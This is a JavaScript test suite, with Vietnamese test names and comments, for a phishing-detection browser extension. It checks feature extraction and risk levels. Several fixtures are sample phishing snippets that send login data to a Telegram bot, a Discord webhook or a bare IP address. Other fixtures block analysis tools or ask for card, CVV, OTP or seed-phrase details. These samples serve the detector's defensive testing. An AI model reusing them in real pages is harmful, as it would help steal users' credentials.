// Chạy: node --test tests/hanhvi.test.mjs
import test from "node:test";
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
await import("../extension/features.js");
import { danhGia, MUC } from "../extension/detect.js";

const F = globalThis.NCKHFeatures;
const d = JSON.parse(readFileSync(new URL("../extension/brands.json", import.meta.url), "utf8"));
const cauHinh = { thuongHieu: d.thuongHieu, congThanhToan: d.congThanhToan };
const ma = (html, url = "https://trang-la.example/") => F.phanTich(html, url).tinHieu.map((t) => t.ma);

const TOKEN = "123456789:AAFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKE0";
const dangNhap = (extra = "", body = "") => `<html lang="vi"><head><title>Đăng nhập</title>${extra}</head><body>${body}<form action="/dang-nhap"><input name="user"><input type="password" name="pw"></form></body></html>`;

test("B: token Telegram trong script -> tín hiệu mạnh -> nguy hiểm", () => {
  const html = dangNhap(`<script>fetch("https://api.telegram.org/bot${TOKEN}/sendMessage",{method:"POST"})</script>`);
  assert.ok(ma(html).includes("B_TELEGRAM"));
  assert.equal(F.phanTich(html, "https://a.example/").ketLuan, "nguy-hiem");
});
test("B: webhook Discord và gửi tới IP trần", () => {
  assert.ok(ma(dangNhap(`<script>fetch("https://discord.com/api/webhooks/123456/abcDEF")</script>`)).includes("B_DISCORD"));
  assert.ok(ma(dangNhap(`<script>fetch("http://45.12.9.7/post.php",{method:"POST"})</script>`)).includes("B_GUI_TOI_IP"));
});
test("B: form gửi sang miền khác chỉ là tín hiệu vừa, một mình không đủ để cảnh báo", () => {
  const html = `<form action="https://khac.example/nhan"><input type="password"></form>`;
  assert.deepEqual(ma(html), ["B_FORM_NGOAI"]);
  assert.equal(F.phanTich(html, "https://a.example/").ketLuan, "khong-ro");
});
test("C: chặn chuột phải + F12 + tra IP -> đáng ngờ", () => {
  const html = dangNhap(`<script>document.addEventListener("contextmenu",e=>e.preventDefault());document.onkeydown=e=>{if(e.keyCode==123)return false};fetch("https://ipapi.co/json/")</script>`);
  const m = ma(html);
  assert.ok(m.includes("C_CHAN_PHAN_TICH") && m.includes("B_TRA_IP"));
  assert.equal(F.phanTich(html, "https://a.example/").ketLuan, "dang-ngo");
});
test("C: dấu 'saved from url' và document.write(unescape)", () => {
  const m = ma(`<!-- saved from url=(0040)https://that.example/ --><script>document.write(unescape("%3Cp%3E"))</script>`);
  assert.ok(m.includes("C_SAO_CHEP_TRANG") && m.includes("C_GHI_TRANG_MA_HOA"));
});
test("D: hỏi gộp thẻ + CVV + OTP + CCCD -> đáng ngờ", () => {
  const html = `<input name="card_number"><input name="cvv"><input autocomplete="one-time-code"><input name="so_cccd">`;
  assert.ok(ma(html).includes("D_HOI_GOP_THE"));
  // Trên dữ liệu PhreshPhish tín hiệu này cũng gặp ở trang hợp lệ (thanh toán), nên chỉ ở mức vừa.
  assert.equal(F.phanTich(html, "https://a.example/").ketLuan, "dang-ngo");
});
test("trang đăng nhập bình thường không có tín hiệu nào", () => {
  const html = dangNhap(`<script src="/app.js"></script>`, `<a href="/ve-chung-toi">Về chúng tôi</a><img src="/logo.png">`);
  assert.deepEqual(ma(html, "https://ngan-hang.example/"), []);
});
test("giá trị người dùng nhập không bao giờ được đọc", () => {
  const f = F.extract(`<input type="password" value="matkhau-bi-mat">`, "https://a.example/");
  assert.equal(JSON.stringify(f).includes("matkhau"), false);
});
test("vector có độ dài cố định, toàn số hữu hạn", () => {
  const v = F.vector("<html></html>", "https://a.example/");
  assert.equal(v.length, F.names.length);
  assert.ok(v.every(Number.isFinite));
  assert.equal(F.vector("", "không phải url").length, F.names.length);
});
test("tích hợp danhGia: hành vi nâng mức, nhưng cổng thanh toán vẫn an toàn", () => {
  const html = dangNhap(`<script>fetch("https://api.telegram.org/bot${TOKEN}/sendMessage")</script>`);
  const p = F.phanTich(html, "https://blog.example.com/");
  const tinHieu = { truongNhay: ["mat-khau"], title: "Blog", headings: [], logo: [], hanhVi: { tinHieu: p.tinHieu, ketLuan: p.ketLuan } };
  assert.equal(danhGia({ pageUrl: "https://blog.example.com/", tinHieu, cauHinh }).muc, MUC.NGUY_HIEM);
  assert.equal(danhGia({ pageUrl: "https://pay.vnpay.vn/", tinHieu, cauHinh }).muc, MUC.AN_TOAN);
});

test("mồi nhử ví crypto đủ một mình để thành đáng ngờ", () => {
  const html = "<p>Connect your wallet and enter your seed phrase to claim.</p>";
  assert.ok(ma(html).includes("D_MOI_NHU_VI_CRYPTO"));
  assert.equal(F.phanTich(html, "https://a.example/").ketLuan, "dang-ngo");
});
test("mô hình học máy nâng lên đáng ngờ nhưng không áp lên trang khớp miền chính chủ", () => {
  const hv = { tinHieu: [{ ma: "B_FORM_NGOAI", manh: "vua", moTa: "x" }], ketLuan: "khong-ro" };
  const th = (title) => ({ truongNhay: ["mat-khau"], title, headings: [], logo: [], hanhVi: hv });
  const mh = { xacSuat: 0.97, nguong: 0.95 };
  assert.equal(danhGia({ pageUrl: "https://abc.example/", tinHieu: th("Blog"), cauHinh, mauHinh: mh }).muc, MUC.DANG_NGO);
  assert.equal(danhGia({ pageUrl: "https://abc.example/", tinHieu: th("Blog"), cauHinh, mauHinh: { xacSuat: 0.5, nguong: 0.95 } }).muc, MUC.AN_TOAN);
  assert.equal(danhGia({ pageUrl: "https://www.vietcombank.com.vn/", tinHieu: th("Vietcombank"), cauHinh, mauHinh: mh }).muc, MUC.AN_TOAN);
});
test("v0.10: mô hình chấm cả trang KHÔNG có ô nhạy cảm, hai ngưỡng đáng ngờ / nguy hiểm", () => {
  const hv = { tinHieu: [], ketLuan: "khong-ro", dacTrung: { u_free_host: 1 } };
  const tinHieu = { truongNhay: [], title: "Sign in", headings: [], logo: [], hanhVi: hv };
  const mh = (p) => ({ xacSuat: p, nguong: 0.98, nguongNguyHiem: 0.999 });
  assert.equal(danhGia({ pageUrl: "https://abc.weebly.com/", tinHieu, cauHinh, mauHinh: mh(0.5) }).muc, MUC.KHONG_AP_DUNG);
  const dn = danhGia({ pageUrl: "https://abc.weebly.com/", tinHieu, cauHinh, mauHinh: mh(0.99) });
  assert.equal(dn.muc, MUC.DANG_NGO);
  assert.ok(dn.lyDo.some((l) => /nền tảng tạo web miễn phí/.test(l)));
  assert.equal(danhGia({ pageUrl: "https://abc.weebly.com/", tinHieu, cauHinh, mauHinh: mh(0.9999) }).muc, MUC.NGUY_HIEM);
});
test("v0.10: mô hình không bao giờ cảnh báo cổng thanh toán hay miền chính chủ, kể cả trang không có ô nhập", () => {
  const tinHieu = { truongNhay: [], title: "Vietcombank", headings: [], logo: [], hanhVi: { tinHieu: [], ketLuan: "khong-ro", dacTrung: {} } };
  const mh = { xacSuat: 0.9999, nguong: 0.98, nguongNguyHiem: 0.999 };
  assert.equal(danhGia({ pageUrl: "https://www.vietcombank.com.vn/", tinHieu, cauHinh, mauHinh: mh }).muc, MUC.KHONG_AP_DUNG);
  assert.equal(danhGia({ pageUrl: "https://pay.vnpay.vn/", tinHieu: { ...tinHieu, title: "Thanh toán" }, cauHinh, mauHinh: mh }).muc, MUC.KHONG_AP_DUNG);
});
test("v0.10: luật hành vi mức vừa chỉ nâng lên đáng ngờ khi mô hình đồng tình (điểm >= 0,5)", () => {
  const hv = { tinHieu: [{ ma: "B_FORM_NGOAI", manh: "vua", moTa: "a" }, { ma: "B_TRA_IP", manh: "vua", moTa: "b" }], ketLuan: "dang-ngo", dacTrung: {} };
  const tinHieu = { truongNhay: ["mat-khau"], title: "Blog", headings: [], logo: [], hanhVi: hv };
  const mh = (p) => ({ xacSuat: p, nguong: 0.98 });
  assert.equal(danhGia({ pageUrl: "https://abc.example/", tinHieu, cauHinh, mauHinh: mh(0.2) }).muc, MUC.AN_TOAN);
  assert.equal(danhGia({ pageUrl: "https://abc.example/", tinHieu, cauHinh, mauHinh: mh(0.6) }).muc, MUC.DANG_NGO);
  // Tín hiệu mạnh vẫn đủ một mình.
  const manh = { ...hv, tinHieu: [{ ma: "B_TELEGRAM", manh: "manh", moTa: "t" }], ketLuan: "nguy-hiem" };
  assert.equal(danhGia({ pageUrl: "https://abc.example/", tinHieu: { ...tinHieu, hanhVi: manh }, cauHinh, mauHinh: mh(0.1) }).muc, MUC.NGUY_HIEM);
});
test("đặc trưng v0.10: nền tảng miễn phí, trang sao chép thương hiệu khác, miền gần đúng", () => {
  const html = `<html><head><title>Microsoft Office 365</title><link rel="icon" href="https://www.microsoft.com/favicon.ico"></head><body>
    <a href="https://www.microsoft.com/privacy">a</a><a href="https://www.microsoft.com/terms">b</a><img src="https://www.microsoft.com/logo.png">
    <form action="next.php"><input type="email" name="login"><input type="password"></form></body></html>`;
  const f = F.extract(html, "https://office-verify.weebly.com/login.html");
  assert.equal(f.u_free_host, 1);
  assert.equal(f.i_top_ext_in_title, 1);
  assert.equal(f.i_favicon_ext, 1);
  assert.equal(f.u_sub_depth, 0); // office-verify.weebly.com là "miền đăng ký" trên nền tảng miễn phí
  const that = F.extract(`<title>Vietcombank</title><a href="/a">a</a>`, "https://www.vietcombank.com.vn/");
  assert.equal(that.i_title_in_host, 1);
  assert.equal(that.u_reg_len, "vietcombank".length);
  assert.equal(that.u_free_host, 0);
});
test("túi từ băm ổn định và không chứa trùng", () => {
  const p1 = F.phanTich("<title>Sign in</title><p>verify your account</p>", "https://a.example/login");
  const p2 = F.phanTich("<title>Sign in</title><p>verify your account</p>", "https://a.example/login");
  assert.deepEqual(p1.token, p2.token);
  assert.equal(new Set(p1.token).size, p1.token.length);
  assert.ok(p1.token.every((h) => Number.isInteger(h) && h >= 0 && h < 2 ** 32));
});
